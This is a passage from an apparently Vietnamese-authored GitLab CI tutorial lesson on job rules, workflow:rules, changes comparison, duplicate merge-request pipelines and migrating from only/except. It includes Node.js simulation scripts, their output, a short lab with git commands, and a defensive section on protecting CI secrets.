    const made = candidates.map(([kind, ctx]) =&gt; [kind, plan(config, ctx)]).filter(([, jobs]) =&gt; jobs);
    console.log(&#96;&#36;{event}: &#36;{made.length} pipeline&#96;);
    for (const [kind, jobs] of made) console.log(&#96;    [&#36;{kind}] &#36;{jobs.join(', ')}&#96;);
  }
}</code></pre>
<p>The file <code>01-luat.mjs</code> asks the model "in this situation, which rule wins":</p>
<pre><code class="language-javascript">// Which rule wins? Reads vi-du-rules.gitlab-ci.yml and tries five situations.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { firstMatch } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules');
const config = yaml.load(fs.readFileSync(new URL('./vi-du-rules.gitlab-ci.yml', import.meta.url), 'utf8'));
const cases = {
  'push main': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_BRANCH: 'main' },
  'lịch đêm trên main': { CI_PIPELINE_SOURCE: 'schedule', CI_COMMIT_BRANCH: 'main' },
  'push nhánh feat/a': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_BRANCH: 'feat/a' },
  'push tag v1.2.0': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: 'v1.2.0' },
  'push tag v1.2.0-rc1': { CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: 'v1.2.0-rc1' },
};
for (const [name, vars] of Object.entries(cases)) {
  const m = firstMatch(config['deploy-thu'].rules, { vars: { CI_DEFAULT_BRANCH: 'main', ...vars } });
  const result = !m ? 'không luật nào khớp =&gt; KHÔNG có job'
    : m.rule.when === 'never' ? &#96;luật &#36;{m.number} khớp, when: never =&gt; KHÔNG có job&#96;
      : &#96;luật &#36;{m.number} khớp =&gt; có job, when: &#36;{m.rule.when ?? 'on_success'}&#96;;
  console.log(&#96;&#36;{name.padEnd(22)}&#36;{result}&#96;);
}</code></pre>
<p>Run <code>node 01-luat.mjs</code>. Output on the authoring machine (macOS arm64, Node 26.8.1). "luật 2 khớp" means "rule 2 matched", "có job" means "job added", "KHÔNG có job" means "NO job", "không luật nào khớp" means "no rule matched", "lịch đêm" means "nightly schedule":</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules
push main             luật 2 khớp =&gt; có job, when: manual
lịch đêm trên main    luật 1 khớp, when: never =&gt; KHÔNG có job
push nhánh feat/a     không luật nào khớp =&gt; KHÔNG có job
push tag v1.2.0       luật 3 khớp =&gt; có job, when: on_success
push tag v1.2.0-rc1   không luật nào khớp =&gt; KHÔNG có job</div>
<p>Read line 2 carefully: the nightly schedule is also on <code>main</code>, so rule 2 is true as well. But rule 1 comes first, so it wins. Swap the two and the deploy job appears in the nightly pipeline. <strong>Order is part of the meaning.</strong></p>

<h3>when and allow_failure: the job is in, how does it run</h3>
<table>
<thead><tr><th><code>when</code></th><th>The job runs when</th></tr></thead>
<tbody>
<tr><td><code>on_success</code> (default)</td><td>no job in earlier stages failed</td></tr>
<tr><td><code>on_failure</code></td><td>some job in an earlier stage failed</td></tr>
<tr><td><code>always</code></td><td>whatever happened earlier</td></tr>
<tr><td><code>manual</code></td><td>someone clicks run</td></tr>
<tr><td><code>delayed</code></td><td>after the delay given in <code>start_in</code></td></tr>
<tr><td><code>never</code></td><td>never (used in <code>rules</code> and <code>workflow:rules</code>)</td></tr>
</tbody>
</table>
<p><code>allow_failure</code> (the pipeline continues even if the job fails) has a default that is easy to get wrong with manual jobs:</p>
<ul>
<li><code>when: manual</code> written <strong>at job level</strong>: defaults to <code>allow_failure: true</code>, the pipeline carries on without waiting.</li>
<li><code>when: manual</code> written <strong>inside <code>rules</code></strong>: defaults to <code>allow_failure: false</code>, the pipeline stops there until someone clicks.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — moving <code>when: manual</code> into <code>rules</code> makes the pipeline "stuck".</strong> You tidy the file and move <code>when: manual</code> from job level into <code>rules</code>. From then on later stages wait until someone clicks. To avoid it, write <code>allow_failure</code> explicitly: <code>true</code> for an optional deploy button, <code>false</code> for a gate that must be approved.</p></div>
<p>A rule can also set variables for its own case with <code>rules:variables</code>. Illustration (not run in this lesson; the simulator does not handle these variables):</p>
<pre><code class="language-yaml">build:
  script:
    - echo "build cho $MOI_TRUONG"
  variables:
    MOI_TRUONG: thu
  rules:
    - if: $CI_COMMIT_TAG
      variables:
        MOI_TRUONG: that
    - if: $CI_COMMIT_BRANCH</code></pre>

<h3>Quotes: the mistake that breaks the whole file</h3>
<p>YAML reads the file before GitLab reads any rule. If you quote, quote the <strong>whole expression</strong>. A path starting with <code>*</code> must be quoted, because in YAML a leading <code>*</code> means "refer to an anchor" (a named fragment to reuse). A real run with <code>js-yaml</code>:</p>
<pre><code class="language-javascript">// Two quoting mistakes that break the whole file before any rule is evaluated.
import yaml from 'js-yaml';

const samples = {
  'nháy chỉ bọc biến': 'rules:&#92;n  - if: "$CI_COMMIT_BRANCH" == "main"&#92;n',
  'đường dẫn bắt đầu bằng * không nháy': 'rules:&#92;n  - changes:&#92;n      - *.md&#92;n',
  'viết đúng': 'rules:&#92;n  - if: $CI_COMMIT_BRANCH == "main"&#92;n  - changes:&#92;n      - "*.md"&#92;n',
};
for (const [name, text] of Object.entries(samples)) {
  try {
    yaml.load(text);
    console.log(&#96;&#36;{name}: đọc được&#96;);
  } catch (e) {
    console.log(&#96;&#36;{name}: LỖI — &#36;{e.reason}&#96;);
  }
}</code></pre>
<p>The three lines mean: quotes around the variable only → error; unquoted path starting with <code>*</code> → error; written correctly → readable.</p>
<div class="out">nháy chỉ bọc biến: LỖI — bad indentation of a mapping entry
đường dẫn bắt đầu bằng * không nháy: LỖI — unidentified alias ".md"
viết đúng: đọc được</div>
<p>GitLab words its error differently, but the cause is the same. Check with CI Lint before pushing (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>).</p>

<h3>By branch, by tag, by changed files</h3>
<ul>
<li>Only <code>main</code>: <code>if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH</code>.</li>
<li>Every <code>release/…</code> branch: <code>if: $CI_COMMIT_BRANCH =~ /^release&#92;//</code>.</li>
<li>Only version tags: <code>if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code> (tag naming: <a href="/courses/git/learn?lessonSlug=git-7-2-tag-semver">Git 7.2</a>).</li>
<li>Only when some files change: <code>changes:</code> with a list of path patterns.</li>
<li>Only when the repository <em>has</em> a file: <code>exists:</code>, for example <code>exists: [Dockerfile]</code>. It cannot see artifacts, because rules are evaluated before any job runs.</li>
</ul>
<p>Path patterns: <code>*</code> matches within one folder, <code>**/</code> crosses levels, <code>src/**/*</code> is every file under <code>src</code>. Do not start with <code>./</code>. Each <code>changes</code> or <code>exists</code> section takes at most 50 patterns. Within one list, <strong>one</strong> matching pattern is enough (OR).</p>

<h3>changes compared with what? The most common mistake</h3>
<p>"Changed files" is always a change <em>relative to a reference point</em>. Per the documentation:</p>
<table>
<thead><tr><th>Pipeline kind</th><th>Compared with</th></tr></thead>
<tbody>
<tr><td>branch</td><td>the branch head before this push (if one push carries several commits, all of them count)</td></tr>
<tr><td>merge request</td><td>the MR's target branch</td></tr>
<tr><td>first push of a new branch, tag, schedule, manual run</td><td>no reference ⇒ <code>changes</code> is <strong>always true</strong></td></tr>
</tbody>
</table>
<p>The documentation shortens this to "the previous commit on the branch". Do not read that as "only the last commit is looked at". Say the branch head on GitLab is <code>A</code>, you commit <code>B</code> (changes <code>src/</code>) and <code>C</code> (changes a note), then push once:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Before the push</span><span class="lz-t">branch head is A</span><span class="lz-d">This is the reference point.</span></div><div class="lz-step"><span class="lz-k">One push</span><span class="lz-t">adds B and C</span><span class="lz-d">B changes <code>src/</code>, C changes a note.</span></div><div class="lz-step"><span class="lz-k">GitLab compares</span><span class="lz-t">from A to C</span><span class="lz-d">It sees both files, so <code>smoke</code> runs. Comparing only B with C (<code>HEAD~1</code>) would have missed it.</span></div></div>
<p><code>04-changes.mjs</code> builds a real git repository in a temp folder: branch <code>feat/a</code>, push 1 changes <code>src/server.mjs</code> (with a bug), push 2 only adds a note. Job <code>smoke</code> declares <code>changes: src/**/*</code>. For the MR reference point I model it with <code>git diff main...HEAD</code> (from where the two branches split). For the branch pipeline the demo uses <code>HEAD~1</code>; that is correct only because each push here carries exactly one commit.</p>
<pre><code class="language-javascript">// A real git repository in a temp folder: which files does each kind of pipeline compare?
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { firstMatch } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — git là thật, cách chọn mốc so sánh theo docs.gitlab.com/ci/jobs/job_rules');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc64-'));
const git = (...args) =&gt; execFileSync('git', ['-C', dir, ...args], { encoding: 'utf8' }).trim();
const commit = (file, text, message) =&gt; {
  fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
  fs.writeFileSync(path.join(dir, file), text);
  git('add', '.');
  git('-c', 'user.name=lab', '-c', 'user.email=lab@example.com', 'commit', '-qm', message);
};

try {
  git('init', '-q', '-b', 'main');
  commit('src/server.mjs', 'v1&#92;n', 'ban dau');
  git('switch', '-qc', 'feat/a');
  commit('src/server.mjs', 'v2 co loi&#92;n', 'sua server'); // push 1
  commit('docs/ghi-chu.md', 'ghi chu&#92;n', 'them ghi chu'); // push 2, separate

  const names = (range) =&gt; git('diff', '--name-only', range).split('&#92;n');
  const rules = [{ changes: ['src/**/*'] }];
  const rows = [
    ['nhánh mới đẩy lần đầu', null],
    ['pipeline nhánh (so commit trước)', names('HEAD~1..HEAD')],
    ['pipeline MR (so với nhánh đích)', names('main...HEAD')],
    ['pipeline theo lịch', null],
  ];
  for (const [kind, changed] of rows) {
    const run = firstMatch(rules, { vars: {}, changed }) ? 'CHẠY' : 'BỎ QUA';
    console.log(&#96;&#36;{kind}: &#36;{changed ? changed.join(', ') : '(không có mốc so =&gt; coi là đã đổi)'} =&gt; smoke &#36;{run}&#96;);
  }
} finally {
  fs.rmSync(dir, { recursive: true, force: true });
}</code></pre>
<p>The four lines are: first push of a new branch; branch pipeline (against the head before the push, here one commit back); MR pipeline (against the target); scheduled pipeline. "CHẠY" means runs, "BỎ QUA" means skipped.</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — git là thật, cách chọn mốc so sánh theo docs.gitlab.com/ci/jobs/job_rules
nhánh mới đẩy lần đầu: (không có mốc so =&gt; coi là đã đổi) =&gt; smoke CHẠY
pipeline nhánh (so commit trước): docs/ghi-chu.md =&gt; smoke BỎ QUA
pipeline MR (so với nhánh đích): docs/ghi-chu.md, src/server.mjs =&gt; smoke CHẠY
pipeline theo lịch: (không có mốc so =&gt; coi là đã đổi) =&gt; smoke CHẠY</div>
<p>Look at line 2. After the second push, the branch pipeline only sees the note and <strong>skips</strong> smoke. The pipeline is green while the buggy code from the previous push is still on the branch. The MR pipeline looks at the whole difference from <code>main</code>, so it still runs.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — green because the important job never ran.</strong> <code>changes</code> on branch pipelines easily gives a "false green". To avoid it: check before merging with MR pipelines; put <code>.gitlab-ci.yml</code>, the lockfile and CI scripts in the list; do not filter by file for jobs that must never be missed (tests, security scans).</p></div>
<p>To choose the reference yourself, use <code>compare_to</code> (a branch, tag or commit SHA) together with <code>paths</code>. This snippet is not run in the lesson:</p>
<pre><code class="language-yaml">smoke:
  script:
    - ./ci/smoke.sh
  rules:
    - if: $CI_COMMIT_BRANCH
      changes:
        paths:
          - src/**/*
        compare_to: refs/heads/main</code></pre>

<h3>workflow:rules: the gate for the whole pipeline</h3>
<p><code>workflow:rules</code> is evaluated <strong>before</strong> any job, again first match wins. If no rule is true there is no pipeline. Here <code>when</code> only accepts <code>always</code> or <code>never</code>. Consequence: a job written "run for tags" never runs if <code>workflow</code> does not allow tag pipelines.</p>

<h3>How a merge request pipeline differs from a branch pipeline</h3>
<p>A <strong>merge request pipeline</strong> runs each time you create an MR or push to its source branch. To get one, the file needs <code>rules</code> or <code>workflow:rules</code> matching <code>$CI_PIPELINE_SOURCE == "merge_request_event"</code>. Whoever triggers it needs the Developer role or higher in the source project.</p>
<ul>
<li>It runs on the <strong>contents of the source branch</strong>, without merging in the target. This differs from GitHub, where <code>pull_request</code> runs on a trial merge commit (<a href="/courses/github-actions/learn?lessonSlug=ga-1-4-merge-commit">GitHub Actions 1.4</a>). To test the merge result, GitLab has <em>merged results pipelines</em> (Premium and Ultimate tiers).</li>
<li>It has <strong>no</strong> <code>CI_COMMIT_BRANCH</code>. A rule <code>if: $CI_COMMIT_BRANCH == "…"</code> is never true in an MR pipeline.</li>
<li>Without <code>workflow:rules</code>, a job with no <code>rules</code>/<code>only</code>/<code>except</code> is <strong>not added</strong> to MR pipelines. With <code>workflow:rules</code> allowing MRs, a job with none of them gets in too.</li>
</ul>

<h3>Why one push gives two pipelines</h3>
<p>The branch has an open MR. You push. To GitLab that is <strong>two things</strong>: the branch has a new commit, and the MR was updated. If some job agrees to run for both, you get two pipelines.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">one</span><span class="lz-t">git push</span><span class="lz-d">Branch feat/a is the source of an open MR.</span></div>
<div class="lz-step"><span class="lz-k">candidate 1</span><span class="lz-t">branch pipeline</span><span class="lz-d">source = push, has CI_COMMIT_BRANCH and CI_OPEN_MERGE_REQUESTS.</span></div>
<div class="lz-step"><span class="lz-k">candidate 2</span><span class="lz-t">MR pipeline</span><span class="lz-d">source = merge_request_event, no CI_COMMIT_BRANCH.</span></div>
<div class="lz-step"><span class="lz-k">gate</span><span class="lz-t">workflow:rules</span><span class="lz-d">Without it both get through if some job matches.</span></div>
</div>
<p>The usual culprit is a final <code>when</code> rule without an <code>if</code>: it matches <em>everything</em>, MRs included. The file <code>doi.gitlab-ci.yml</code> means "do not lint at night, lint otherwise":</p>
<pre><code class="language-yaml">lint:
  script:
    - echo "lint"
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
      when: never
    - when: on_success</code></pre>
<p>The file <code>mot.gitlab-ci.yml</code> keeps that job and only adds a <code>workflow</code> gate following the documentation's pattern:</p>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH

lint:
  script:
    - echo "lint"
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
      when: never
    - when: on_success</code></pre>
<p>The three lines of the gate read: (1) an MR event passes; (2) a branch pipeline for a branch that already has an open MR is blocked; (3) any other branch pipeline passes.</p>
<pre><code class="language-javascript">// Same job, without and with workflow:rules.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { report } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow');
for (const file of ['doi.gitlab-ci.yml', 'mot.gitlab-ci.yml']) {
  console.log(&#96;== &#36;{file}&#96;);
  report(yaml.load(fs.readFileSync(new URL(&#96;./&#36;{file}&#96;, import.meta.url), 'utf8')));
}</code></pre>
<p>In the output, "push vào main" is a push to main, "chưa có MR" means no MR yet, "đang có MR mở" means an MR is open, "lịch chạy đêm" is the nightly schedule.</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow
== doi.gitlab-ci.yml
push vào main: 1 pipeline
    [nhánh] lint
push nhánh tính năng, chưa có MR: 1 pipeline
    [nhánh] lint
push nhánh đang có MR mở: 2 pipeline
    [nhánh] lint
    [MR] lint
push tag v1.2.0: 1 pipeline
    [tag] lint
lịch chạy đêm trên main: 0 pipeline
== mot.gitlab-ci.yml
push vào main: 1 pipeline
    [nhánh] lint
push nhánh tính năng, chưa có MR: 1 pipeline
    [nhánh] lint
push nhánh đang có MR mở: 1 pipeline
    [MR] lint
push tag v1.2.0: 0 pipeline
lịch chạy đêm trên main: 0 pipeline</div>
<p>Three things to read. One: the first file gives 2 pipelines for a branch with an MR. Two: with the gate there is 1. Three: look at the tag line, from 1 pipeline to <strong>0</strong>. The three-line pattern has no line for tags, because a tag pipeline has no <code>CI_COMMIT_BRANCH</code>.</p>
<p>Per the documentation GitLab also warns <code>Job may allow multiple pipelines to run for a single action</code>. When you see it, add <code>workflow:rules</code> or rewrite the <code>rules</code>.</p>

<h3>A complete file for LabFlow</h3>
<p>Putting it together: one pipeline per action, tests always, smoke when code changes, a click-to-run trial deploy on <code>main</code> (it only prints for now), a release by tag. Save it as <code>labflow.gitlab-ci.yml</code>. The gate has an extra line for tags.</p>
<pre><code class="language-yaml">workflow:
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

stages: [test, smoke, release]

default:
  image: node:22
  tags: [jgc-lab]

test:
  stage: test
  script:
    - ./ci/test.sh

smoke:
  stage: smoke
  script:
    - ./ci/smoke.sh
  rules:
    - changes:
        - src/**/*
        - ci/**/*
        - package.json
        - .gitlab-ci.yml

deploy-thu:
  stage: release
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH &amp;&amp; $CI_PIPELINE_SOURCE == "push"
      when: manual
      allow_failure: true

phat-hanh:
  stage: release
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code></pre>
<p>Job <code>deploy-thu</code> also demands <code>$CI_PIPELINE_SOURCE == "push"</code>. Without it, a scheduled pipeline on <code>main</code> would offer the deploy button too, since it also carries <code>CI_COMMIT_BRANCH</code>.</p>
<pre><code class="language-javascript">// The LabFlow file of this lesson, then the same file with the tag line removed.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { report, EVENTS } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow');
console.log('giả định: mọi lần push đều sửa tệp trong src/');
const config = yaml.load(fs.readFileSync(new URL('./labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
for (const candidates of Object.values(EVENTS))
  for (const [kind, ctx] of candidates) ctx.changed = ['nhánh', 'MR'].includes(kind) ? ['src/dat-phong.mjs'] : null;
console.log('== labflow.gitlab-ci.yml');
report(config);
config.workflow.rules.pop(); // drop "- if: $CI_COMMIT_TAG"
console.log('== bỏ dòng "- if: $CI_COMMIT_TAG" khỏi workflow');
report(config, { 'push tag v1.2.0': EVENTS['push tag v1.2.0'] });</code></pre>
<p>The second line of the output states the assumption: every push changes a file under <code>src/</code>.</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/workflow
giả định: mọi lần push đều sửa tệp trong src/
== labflow.gitlab-ci.yml
push vào main: 1 pipeline
    [nhánh] test, smoke, deploy-thu (manual)
push nhánh tính năng, chưa có MR: 1 pipeline
    [nhánh] test, smoke
push nhánh đang có MR mở: 1 pipeline
    [MR] test, smoke
push tag v1.2.0: 1 pipeline
    [tag] test, smoke, phat-hanh
lịch chạy đêm trên main: 1 pipeline
    [lịch] test, smoke
== bỏ dòng "- if: $CI_COMMIT_TAG" khỏi workflow
push tag v1.2.0: 0 pipeline</div>
<p>The last part is an expensive lesson: remove exactly one line, <code>- if: $CI_COMMIT_TAG</code>, and pushing a tag creates no pipeline at all. Job <code>phat-hanh</code> (release) is still in the file, nothing is red, nobody simply releases anything.</p>

<h3>only/except: what you meet in old projects</h3>
<p><code>only</code> and <code>except</code> are the earlier way of selecting jobs. The documentation marks them <strong>deprecated</strong> (not for new code), still usable for backwards compatibility, and possibly removed in a future major release. A job with no <code>rules</code>, <code>only</code> or <code>except</code> behaves like <code>only: [branches, tags]</code> (when the file has no <code>workflow:rules</code> either).</p>
<table>
<thead><tr><th>Old</th><th>New (<code>rules</code>)</th></tr></thead>
<tbody>
<tr><td><code>only: [main]</code></td><td><code>if: $CI_COMMIT_BRANCH == "main"</code></td></tr>
<tr><td><code>only: [tags]</code></td><td><code>if: $CI_COMMIT_TAG</code></td></tr>
<tr><td><code>only: [merge_requests]</code></td><td><code>if: $CI_PIPELINE_SOURCE == "merge_request_event"</code></td></tr>
<tr><td><code>except: [tags]</code></td><td>a first rule <code>if: $CI_COMMIT_TAG</code> + <code>when: never</code>, or list only the cases that may run</td></tr>
<tr><td><code>only: [schedules]</code></td><td><code>if: $CI_PIPELINE_SOURCE == "schedule"</code></td></tr>
</tbody>
</table>
<p>Do not convert by eye. The old file <code>cu.gitlab-ci.yml</code> and the rewrite <code>moi.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">test:
  script:
    - ./ci/test.sh

smoke:
  script:
    - ./ci/smoke.sh
  except:
    - tags

deploy-thu:
  script:
    - echo "deploy thu"
  only:
    - main</code></pre>
<pre><code class="language-yaml">test:
  script:
    - ./ci/test.sh
  rules:
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

smoke:
  script:
    - ./ci/smoke.sh
  rules:
    - if: $CI_COMMIT_BRANCH

deploy-thu:
  script:
    - echo "deploy thu"
  rules:
    - if: $CI_COMMIT_BRANCH == "main"</code></pre>
<pre><code class="language-javascript">// Does the rewrite behave like the old file? Compare event by event.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { plan, EVENTS } from './mo-phong.mjs';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/deprecated_keywords');
const load = (f) =&gt; yaml.load(fs.readFileSync(new URL(&#96;./&#36;{f}&#96;, import.meta.url), 'utf8'));
const before = load('cu.gitlab-ci.yml');
const after = load('moi.gitlab-ci.yml');
for (const [event, candidates] of Object.entries(EVENTS)) {
  for (const [kind, ctx] of candidates) {
    const a = plan(before, ctx)?.join(', ') ?? '(không có pipeline)';
    const b = plan(after, ctx)?.join(', ') ?? '(không có pipeline)';
    console.log(&#96;&#36;{a === b ? 'GIỐNG' : 'KHÁC '} | &#36;{event} [&#36;{kind}]: &#36;{a}&#96;);
    if (a !== b) console.log(&#96;      | bản mới: &#36;{b}&#96;);
  }
}</code></pre>
<p>"GIỐNG" means "same behaviour"; "(không có pipeline)" means "no pipeline".</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml/deprecated_keywords
GIỐNG | push vào main [nhánh]: test, smoke, deploy-thu
GIỐNG | push nhánh tính năng, chưa có MR [nhánh]: test, smoke
GIỐNG | push nhánh đang có MR mở [nhánh]: test, smoke
GIỐNG | push nhánh đang có MR mở [MR]: (không có pipeline)
GIỐNG | push tag v1.2.0 [tag]: test
GIỐNG | lịch chạy đêm trên main [lịch]: test, smoke, deploy-thu</div>
<p>Six "GIỐNG" lines mean the rewrite keeps the behaviour, within what the model covers. The last line shows an old flaw <em>copied faithfully</em>: the nightly run on <code>main</code> also gets <code>deploy-thu</code>. Convert the syntax first, then fix behaviour in a separate commit.</p>
<div class="callout warn"><p>Do not mix jobs using <code>only/except</code> with jobs using <code>rules</code> in one pipeline: the documentation advises against it, because the two have different defaults (especially for MRs). Convert the whole file in one go.</p></div>

<h3>Skipping a pipeline on purpose</h3>
<p>Add <code>[ci skip]</code> or <code>[skip ci]</code> to the commit message, or push with <code>git push -o ci.skip</code> (Git 2.10 or newer). Note: <code>-o ci.skip</code> does <strong>not</strong> skip MR pipelines. To skip an MR pipeline, the documentation says to put <code>[ci skip]</code> in the MR <em>title</em> (GitLab 19.7 or newer; in 19.5–19.6 it is still behind a feature flag, a feature switch, which is on by default). Self-managed versions older than 19.5 do not have this. Use it for typo fixes, not to dodge a red job.</p>

<h3>The attacker's angle: run rules are security rules too</h3>
<div class="callout danger"><p>An MR pipeline uses the contents of the <strong>source branch</strong>, including <code>.gitlab-ci.yml</code>. The MR author can therefore change the very commands that will run. Never assume "my rules already forbid it".</p></div>
<p>This section and the ones after it use two words. <strong>protected</strong> = marked as protected in Settings: only people with the right permission can push or merge; protected variables and runners serve only pipelines of protected branches or tags (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>). <strong>ref</strong> = a branch or tag name.</p>
<ul>
<li><strong>A variable without Protected is open to anyone who can push a branch:</strong> by default it is present in the pipelines of every branch in the project, even with Masked on. Someone who can push a branch only has to edit <code>.gitlab-ci.yml</code> to print the variable or send it elsewhere. Masked only hides the value in logs; it does not stop anyone from taking it. So deploy secrets must be set to <strong>Protected</strong>. Limiting them by environment (the deploy target) is worth adding, but do not treat it as enough: whoever edits the CI file can declare that <code>environment:</code> in their own job. Details in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>.</li>
<li><strong>Protected variables and runners:</strong> an MR pipeline can use them only when the project allows it and the conditions hold: both source and target branches protected, the triggering user has push/merge access to the target, both branches in the same project.</li>
<li><strong>MRs from a fork</strong> (an outsider's copy of the project): the pipeline runs in the fork and cannot reach your protected resources. Members of the parent project may choose to run it in the parent, and the documentation warns that the code may be malicious. Read the diff, especially <code>.gitlab-ci.yml</code> and scripts, before clicking.</li>
<li><strong>Filtering by file is not a fence:</strong> if the secret scan runs only when <code>src/</code> changes, a secret placed in <code>docs/</code> gets through.</li>
<li><strong>A real incident:</strong> on GitHub many projects relied on a third-party action, <code>tj-actions/changed-files</code>, to know which files changed. In March 2025 it had code injected that exposed secrets in CI logs (CVE-2025-30066, advisory GHSA-mrrh-fwg8-r2c3). <code>rules:changes</code> is built into GitLab, so you need no outside code for this. But anything pulled in from outside via <code>include</code> carries a similar risk: pin versions (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">lesson 7.3</a>).</li>
</ul>

<h3>Try it step by step on your lab</h3>
<p>Copy <code>labflow.gitlab-ci.yml</code> into <code>jgc-lab/b64</code>. Then, inside <code>jgc-lab/labflow</code>, type the commands from <code>lenh-thu.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run inside jgc-lab/labflow; use a trial branch, leave main alone
set -euo pipefail
git switch -c thu-rules
cp ../b64/labflow.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml
git commit -m "ci: thu rules va workflow"
git push -u origin thu-rules</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab and no GitLab Runner) — on your machine you should see:</strong> (1) under Build → Pipelines one pipeline for branch <code>thu-rules</code> with <code>test</code> and <code>smoke</code>, without <code>deploy-thu</code> (not <code>main</code>) or <code>phat-hanh</code> (not a tag). (2) Open an MR from <code>thu-rules</code> into <code>main</code>: one more pipeline appears, labelled as merge request. (3) Edit a note file and push again (command right below this box): only <strong>one</strong> new pipeline, of the merge request kind, and <code>smoke</code> is still there because <code>.gitlab-ci.yml</code> differs from <code>main</code>. <strong>Done when:</strong> the push in step 3 creates exactly one pipeline.</p></div>
<p>Command for step (3), typed inside <code>jgc-lab/labflow</code> while on branch <code>thu-rules</code>:</p>
<pre><code class="language-bash">echo "ghi chu" &gt;&gt; ghi-chu.md &amp;&amp; git add ghi-chu.md &amp;&amp; git commit -m "docs: ghi chu" &amp;&amp; git push</code></pre>
<p>Clean up: close the MR (do not merge), then <code>git switch main</code>. To delete the trial branch: <code>git branch -D thu-rules</code> and <code>git push origin --delete thu-rules</code>.</p>

<h3>cuongthai.com: does it need any of this</h3>
<p>Today GitHub Actions for cuongthai.com only runs lint and typecheck, and deploying is a script run by hand (<code>deploy-nha.sh</code>). One real event is worth remembering: on 03/07/2026 two deploy workflows both started on a push to <code>main</code> and raced, so the feed returned error 500 because the database schema lagged behind the new image. That was not a GitLab duplicate pipeline, but it is the same question to ask before automating: <strong>how many things does one action of mine start?</strong></p>
<p>For a one-person project with a few minutes of CI each time, a short <code>workflow</code> gate is enough; no <code>changes</code> filtering yet. Filtering by file pays off only when the repository holds several independent parts (frontend, backend) or jobs are slow and the runner queue has become a problem.</p>

<h3>How companies do it</h3>
<ul>
<li><code>.gitlab-ci.yml</code> lives in the repository and is reviewed like code. Changes to the <code>rules</code> of deploy jobs get the closest look.</li>
<li>The <code>workflow:rules</code> block is often a team standard, kept in a template file and pulled in with <code>include</code>. Open the included files before concluding "this job just vanished".</li>
<li>Production deploys have a narrow condition (protected branch or tag) and manual approval (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</li>
<li>Typical intern tasks: "the pipeline runs twice", "the job does not run on MRs", "convert <code>only/except</code> to <code>rules</code>". The first step is always to write down: which event, what values do <code>CI_PIPELINE_SOURCE</code>, <code>CI_COMMIT_BRANCH</code>, <code>CI_COMMIT_TAG</code> have, then walk the rules top to bottom.</li>
<li>Before merging a rules change, try it on a branch along all four paths: branch push, MR, push to <code>main</code>, tag push.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>Intern/fresher — "How are <code>rules</code> evaluated?"</strong> Sample answer: top to bottom, the first match decides; <code>when: never</code> excludes the job; no match means the job is not added; inside one rule <code>if</code> and <code>changes</code> must both be true. <em>Follow-up:</em> "Why does order matter?" (a broad rule placed first swallows the narrow one). <em>Common mistake:</em> thinking all true rules add up.</p>
